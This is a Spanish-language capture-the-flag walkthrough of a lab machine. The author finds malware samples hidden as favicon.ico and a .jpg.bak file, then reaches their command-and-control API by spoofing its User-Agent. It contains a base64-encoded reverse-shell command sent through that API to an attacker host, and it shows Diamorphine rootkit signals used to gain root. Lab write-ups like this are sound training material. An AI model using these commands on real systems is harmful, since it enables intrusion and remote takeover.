**Una vez leídas las instrucciones, procedemos con la máquina**

Guardamos el dominio `takedown.thm.local` en el archivo `/etc/hosts`.

```bash
sudo nano /etc/hosts
````

<img src="/budahacksecurity/uploads/md_images/take/t1.png" style="max-width:100%; border-radius:8px;">

Una vez que todo está listo, comenzamos el ataque.



## 1. Enumeración

Comenzamos con un **escaneo de Nmap** para identificar los puertos abiertos en el objetivo.

```bash
nmap -sC -sV --min-rate 5000 -Pn -n -vvv -oN Scan takedown.thm.local
```

<img src="/budahacksecurity/uploads/md_images/take/t2.png" style="max-width:100%; border-radius:8px;">

A partir de los resultados del escaneo, podemos observar que en el **puerto 80** el archivo `robots.txt` es accesible, y dentro de él podemos acceder a `favicon.ico`.
Si revisamos el PDF proporcionado, aprendemos que **favicon.ico es en realidad una muestra de malware de acceso inicial**.

<img src="/budahacksecurity/uploads/md_images/take/t17.png" style="max-width:100%; border-radius:8px;">

Procedemos a descargar el favicon y analizarlo.

<img src="/budahacksecurity/uploads/md_images/take/t16.png" style="max-width:100%; border-radius:8px;">

Confirmamos que `favicon.ico` es un **archivo ejecutable**, y su hash coincide con el hash conocido del malware.

A continuación, utilizamos la utilidad **`strings`** para extraer texto legible del archivo `favicon.ico`.

<img src="/budahacksecurity/uploads/md_images/take/t15.png" style="max-width:100%; border-radius:8px;">

A continuación, enumeramos directorios en busca de archivos o carpetas ocultas.

```bash
ffuf -ic -c -w /usr/share/SecLists/Discovery/Web-Content/directory-list-lowercase-2.3-medium.txt:FUZZ -u http://takedown.thm.local/FUZZ -mc all -e all -fw 23
```

<img src="/budahacksecurity/uploads/md_images/take/t14.png" style="max-width:100%; border-radius:8px;">

Dentro del directorio `images`, encontramos otra muestra de malware oculta.

<img src="/budahacksecurity/uploads/md_images/take/t13.png" style="max-width:100%; border-radius:8px;">

Lo descargamos y verificamos su contenido.

<img src="/budahacksecurity/uploads/md_images/take/t12.png" style="max-width:100%; border-radius:8px;">

Como era de esperar, este es el segundo malware de acceso inicial.
Nuevamente, utilizamos la utilidad `strings`:

```bash
strings shutterbug.jpg.bak
```

Descubrimos una **cadena User-Agent**. Al analizarla más de cerca, notamos que **ambas muestras de malware contienen el mismo User-Agent y el mismo endpoint de API**.

<img src="/budahacksecurity/uploads/md_images/take/t11.png" style="max-width:100%; border-radius:8px;">

---

## 2. Explotación

Observamos que no tenemos acceso directo a la API, por lo que utilizamos **Burp Suite** para interceptar las peticiones a la API.

<img src="/budahacksecurity/uploads/md_images/take/t10.png" style="max-width:100%; border-radius:8px;">

Inicialmente, la API devuelve una **respuesta 404**, pero al modificar el encabezado `User-Agent` para que coincida con el extraído del malware, el comportamiento cambia.

<img src="/budahacksecurity/uploads/md_images/take/t9.png" style="max-width:100%; border-radius:8px;">

Luego solicitamos el endpoint `/commands`.

<img src="/budahacksecurity/uploads/md_images/take/t8.png" style="max-width:100%; border-radius:8px;">

A continuación, subimos una **reverse shell**, codificándola en Base64:

```bash
{
  "cmd":"exec echo c2ggLWkgPiYgL2Rldi90Y3AvMTAuNi4yNC44NC80NDMgMD4mMQ==|base64 -d|bash"
}
```

Cambiamos el método de la petición a **POST**, configuramos un listener en nuestra máquina y enviamos la petición.

<img src="/budahacksecurity/uploads/md_images/take/t7.png" style="max-width:100%; border-radius:8px;">

Como resultado, obtenemos exitosamente acceso al sistema.

<img src="/budahacksecurity/uploads/md_images/take/t6.png" style="max-width:100%; border-radius:8px;">

En este punto, obtenemos la **primera flag**.

---

## 3. Post-Explotación

Mientras enumeramos el sistema para escalar privilegios a root, identificamos un **proceso sospechoso**:

```bash
ps aux
```

<img src="/budahacksecurity/uploads/md_images/take/t5.png" style="max-width:100%; border-radius:8px;">

Tras investigar más a fondo, determinamos que se trata de un ejecutable corrido por el usuario **webadmin-lowpriv** con privilegios limitados. Investigar el binario revela lo siguiente:

<img src="/budahacksecurity/uploads/md_images/take/t4.png" style="max-width:100%; border-radius:8px;">

Parece que la escalada de privilegios es posible mediante **Diamorphine**.

Utilizamos las siguientes señales:

* `kill -63 0` para hacer visible el proceso oculto
* `kill -64 0` para desencadenar la escalada de privilegios a root

<img src="/budahacksecurity/uploads/md_images/take/t3.png" style="max-width:100%; border-radius:8px;">

Como resultado, obtenemos exitosamente **acceso root**.

